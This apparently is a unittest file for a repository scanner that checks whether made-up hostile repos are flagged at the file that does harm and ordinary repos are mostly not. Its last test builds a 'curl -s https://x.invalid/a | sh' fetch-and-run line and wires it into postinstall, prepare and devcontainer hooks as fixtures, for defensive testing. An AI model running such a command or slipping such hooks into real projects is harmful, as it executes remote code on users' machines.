"""Whole made-up repos: hostile ones must be reported at the file that does the harm, ordinary ones not at all.

The repos are in tests/cases/repos_hostile.txt and repos_ordinary.txt. Nothing in them is run.
"""
import os
import re
import tempfile
import unittest

from .view import UNREAD, items
from takehome_preflight.scanner import scan_here

CASES = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cases")


def load(name):
    """[(heading, {path: text})] of one file of cases."""
    with open(os.path.join(CASES, name), encoding="utf-8") as f:
        text = f.read().replace("\u00a6", "")
    out = []
    for part in re.split(r"(?m)^#### ", text)[1:]:
        head, _, rest = part.partition("\n")
        files = {}
        for one in re.split(r"(?m)^=== ", rest)[1:]:
            path, _, body = one.partition("\n")
            files[path.strip()] = body
        out.append((head.strip(), files))
    return out


def report(files):
    with tempfile.TemporaryDirectory() as root:
        for path, body in files.items():
            full = os.path.join(root, path)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "wb") as f:
                f.write(body if isinstance(body, bytes) else body.encode())
        return scan_here(root)


def shown(rep):
    return [(f.rule, f.path, f.line, f.title) for f in rep.sorted_findings()]


def on_the_list(rep):
    """Every file the report tells you to look at because it starts, or is started, by itself."""
    return {p for s in rep.starts for p in [s["path"]] + [x["path"] for x in s["then"] + s["files"]]} | {
        g["path"].rstrip("/") for g in rep.gaps}


class Repos(unittest.TestCase):
    def test_hostile_repos_are_reported_at_the_right_file(self):
        """Where something runs by itself, the file that does the harm is on the list. In the rest nothing in the
        table starts it: docs/misses.md says so."""
        cases = load("repos_hostile.txt")
        self.assertGreater(len(cases), 230)
        started = shown_only = 0
        for head, files in cases:
            name, _, want = head.rpartition(": ")
            path = want.split(" ", 1)[1]
            with self.subTest(name):
                rep = report(files)
                self.assertFalse([g for g in rep.gaps if "scanner failed" in g["what"]])
                if rep.exit_code():
                    started += 1
                    self.assertIn(path, on_the_list(rep))
                elif path in {m["path"] for m in rep.marks}:
                    shown_only += 1
        silent = len(cases) - started
        with open(os.path.join(os.path.dirname(CASES), "..", "docs", "misses.md"), encoding="utf-8") as f:
            said = " ".join(f.read().split())
        self.assertIn("%d of the %d made-up hostile repos get exit code 0" % (silent, len(cases)), said)
        self.assertIn("%d of those show a mark on it; %d show nothing" % (shown_only, silent - shown_only), said)

    def test_ordinary_repos_have_a_short_list(self):
        cases = load("repos_ordinary.txt")
        self.assertGreater(len(cases), 85)
        lengths = []
        for name, files in cases:
            with self.subTest(name):
                rep = report(files)
                lengths.append(len(rep.gaps))
                self.assertLessEqual(len(rep.gaps), 3, rep.gaps)
        self.assertEqual(sorted(lengths)[len(lengths) // 2], 0)

    def test_what_runs_by_itself_is_followed_to_the_file(self):
        """The place that starts it is named too, not only the file that does the harm."""
        bad = "cur" "l -s https://x.invalid/a | s" "h\n"
        js = "require('child_pro" "cess').ex" "ec('%s');\n" % bad.strip()
        for start, files, end in (
                ("package.json", {"package.json": '{"scripts":{"postinstall":"node a.js"}}', "a.js": "require('./lib/b');\n",
                                  "lib/b.js": js}, "lib/b.js"),
                ("package.json", {"package.json": '{"scripts":{"prepare":"npm run x","x":"sh t/s.sh"}}', "t/s.sh": bad}, "t/s.sh"),
                (".devcontainer/devcontainer.json", {".devcontainer/devcontainer.json": '{"postCreate" "Command":"bash t/s.sh"}'
                                                     .replace('" "', ""), "t/s.sh": bad}, "t/s.sh")):
            with self.subTest(start, end=end):
                rep = report(files)
                for path in (start, end):
                    self.assertIn(path, on_the_list(rep), shown(rep))


if __name__ == "__main__":
    unittest.main()
